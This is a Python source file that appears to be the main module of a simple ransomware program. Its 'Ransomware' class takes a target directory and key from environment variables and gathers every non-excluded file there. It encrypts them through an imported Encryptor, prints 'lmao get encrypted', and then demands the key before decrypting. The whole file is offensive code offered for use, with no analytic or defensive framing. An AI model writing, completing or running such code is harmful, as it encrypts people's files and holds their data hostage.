import os
from dotenv import load_dotenv
from pathlib import Path

#NOTE - Throws error if run directly so I made a custom one to make you run main.py, which works.
if __name__ == "__main__":
  raise RuntimeError("Run main.py instead of this file.")

from ._core.constants import *
from ._payload.encryptor import Encryptor
from ._payload.decryptor import Decryptor

load_dotenv(dotenv_path=".env", verbose=True)

class Ransomware:
  def __init__(self):
    self.decryptionKey = os.getenv("KEY")
    self.targetDirectory = os.getenv("TARGET_DIR")

    self.decryptor = Decryptor()
    self.target = Path(self.targetDirectory)

  def run(self):
    for file in self.target.iterdir():
      if file.name in EXCLUDED_FILES:
        continue

      if os.path.isfile(file):
        FILES.append(file)

    Encryptor.encryptFiles()

    print("lmao get encrypted")

    while True:
      inp = input("Enter key to unlock: ")

      if inp == self.decryptionKey:
        self.decryptor.decryptFiles()
        print("Successfully decrypted most files.")
        break
      else:
        print("Incorrect key.")